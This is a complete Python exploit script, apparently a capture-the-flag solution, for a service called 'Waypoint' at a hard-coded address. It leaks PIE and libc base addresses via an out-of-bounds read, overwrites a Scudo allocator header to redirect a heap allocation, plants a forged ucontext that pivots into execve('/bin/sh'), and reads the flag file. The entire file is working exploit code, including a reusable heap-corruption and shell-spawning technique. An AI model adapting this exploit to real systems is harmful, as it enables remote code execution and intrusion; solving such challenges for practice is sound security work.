#!/usr/bin/env python3
"""Exploit the Waypoint challenge service and print its flag."""

import re
import socket
import struct
import sys
import time


HOST = "136.71.32.116"
PORT = 6026
PROMPT = b"\x1b[0;36m[ORION-7]\x1b[0m waypoint> "

# Offsets in the bundled libc shipped with public.zip.
LIBC_WRITE = 0x11C7F0
LIBC_EXECVE = 0xEEFF0

REGISTER_SIZE = 0x80
RESERVE_SIZE = 0x20000
WORKSPACE_OFFSET = 0xC000
ALIGNMENT = 0x1000


class Connection:
    def __init__(self, host: str, port: int):
        self.sock = socket.create_connection((host, port), timeout=8)
        self.sock.settimeout(8)

    def recv_until(self, needle: bytes) -> bytes:
        data = bytearray()
        while needle not in data:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise EOFError("connection closed before expected prompt")
            data.extend(chunk)
        return bytes(data)

    def command(self, line: str) -> bytes:
        self.sock.sendall(line.encode() + b"\n")
        return self.recv_until(PROMPT)

    def raw_command(self, line: str, payload: bytes) -> bytes:
        self.sock.sendall(line.encode() + b"\n")
        # These commands call read(0, ...) immediately after parsing the line.
        time.sleep(0.03)
        self.sock.sendall(payload)
        return self.recv_until(PROMPT)


def qword(data: bytes, offset: int) -> int:
    return struct.unpack_from("<Q", data, offset)[0]


def parse_id(output: bytes, action: bytes) -> int:
    match = re.search(action + rb" 0x([0-9a-fA-F]+)", output)
    if not match:
        raise RuntimeError(f"could not parse entry id from {output!r}")
    return int(match.group(1), 16)


def add_leak_channel(conn: Connection, marker: bytes) -> None:
    conn.command("assign " + marker.decode("ascii"))


def find_leak(conn: Connection, markers: list[bytes], contact_ids: list[int]):
    for entry_id in contact_ids:
        output = conn.command(f"audit {entry_id} -512 512")
        sample = output[:512]
        for marker in markers:
            marker_offset = sample.find(marker)
            if marker_offset < 24:
                continue

            callback = qword(sample, marker_offset - 16)
            write_ptr = qword(sample, marker_offset - 8)
            pie_base = callback - 0x28E0  # entry_callback
            libc_base = write_ptr - LIBC_WRITE

            if pie_base & 0xFFF or libc_base & 0xFFF:
                continue
            return pie_base, libc_base, entry_id, marker, marker_offset
    return None


def make_ucontext(workspace: int, libc_base: int) -> bytes:
    packet = bytearray(0x800)
    context_offset = 0x10

    # W stores the pointer consumed by wake; the ucontext begins at W+0x10.
    struct.pack_into("<Q", packet, 0, workspace + context_offset)

    # x86_64 glibc ucontext_t mcontext.gregs offsets from the context base.
    struct.pack_into("<Q", packet, context_offset + 0x68, workspace + 0x300)  # RDI: filename
    struct.pack_into("<Q", packet, context_offset + 0x70, workspace + 0x320)  # RSI: argv
    struct.pack_into("<Q", packet, context_offset + 0x88, 0)  # RDX: envp
    struct.pack_into("<Q", packet, context_offset + 0xA0, workspace + 0x7F8)  # RSP
    struct.pack_into("<Q", packet, context_offset + 0xA8, libc_base + LIBC_EXECVE)  # RIP

    # setcontext executes fldenv using this pointer and ldmxcsr from the context.
    struct.pack_into("<Q", packet, context_offset + 0xE0, workspace + 0x500)
    struct.pack_into("<I", packet, context_offset + 0x1C0, 0x1F80)

    packet[0x300:0x308] = b"/bin/sh\0"
    struct.pack_into("<QQ", packet, 0x320, workspace + 0x300, 0)
    return bytes(packet)


def exploit(host: str, port: int) -> bytes:
    conn = Connection(host, port)
    conn.recv_until(PROMPT)

    markers = [f"WP{idx:06d}".encode() for idx in range(4)]
    for marker in markers:
        add_leak_channel(conn, marker)

    next_id = len(markers)
    contact_ids: list[int] = []
    leak = None

    # Four channel objects plus a small batch of same-class contacts reliably
    # place a channel inside one contact's backwards audit window.
    for batch in range(6):
        for _ in range(32):
            output = conn.command(f"register {REGISTER_SIZE}")
            entry_id = parse_id(output, b"registered")
            if entry_id != next_id:
                raise RuntimeError(f"unexpected entry id {entry_id}, expected {next_id}")
            contact_ids.append(entry_id)
            next_id += 1

        leak = find_leak(conn, markers, contact_ids)
        if leak:
            break

        if batch < 5:
            # More same-size channel allocations increase the chance of an
            # adjacent contact while staying below the 256-entry manifest cap.
            for _ in range(4):
                marker = f"WP{len(markers):06d}".encode()
                markers.append(marker)
                add_leak_channel(conn, marker)
                next_id += 1

    if not leak:
        raise RuntimeError("could not place a channel inside an audit window")

    pie_base, libc_base, entry_id, marker, marker_offset = leak
    workspace = pie_base + WORKSPACE_OFFSET
    print(
        f"[+] leak via entry {entry_id}, marker offset {marker_offset:#x}: "
        f"PIE={pie_base:#x}, libc={libc_base:#x}, workspace={workspace:#x}",
        file=sys.stderr,
    )

    reserve_id = parse_id(conn.command(f"reserve {RESERVE_SIZE}"), b"reserved")

    # The Scudo Header is at user_ptr-0x40. calibrate's -0x30 write reaches
    # Header.CommitBase and Header.CommitSize, which the secondary cache uses
    # as its allocation range.
    fake_commit_base = workspace - ALIGNMENT
    fake_commit_size = RESERVE_SIZE + ALIGNMENT
    overwrite = struct.pack("<QQ", fake_commit_base, fake_commit_size)
    conn.raw_command(f"calibrate {reserve_id} -48 16", overwrite)
    conn.command(f"release {reserve_id}")

    packet = make_ucontext(workspace, libc_base)
    conn.raw_command(f"upload {len(packet)}", packet)
    aligned = conn.command(f"align {RESERVE_SIZE}")
    if b"aligned" not in aligned:
        raise RuntimeError(f"align did not reach relay_workspace: {aligned!r}")
    print("[+] Scudo secondary cache returned relay_workspace", file=sys.stderr)

    conn.sock.sendall(b"wake\n")
    time.sleep(0.15)
    command = b"cat /app/flag.txt; echo __WAYPOINT_DONE__; exit\n"
    conn.sock.sendall(command)

    result = bytearray()
    conn.sock.settimeout(3)
    try:
        while b"__WAYPOINT_DONE__" not in result:
            chunk = conn.sock.recv(4096)
            if not chunk:
                break
            result.extend(chunk)
    except socket.timeout:
        pass
    return bytes(result)


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    output = exploit(host, port)
    sys.stdout.buffer.write(output)
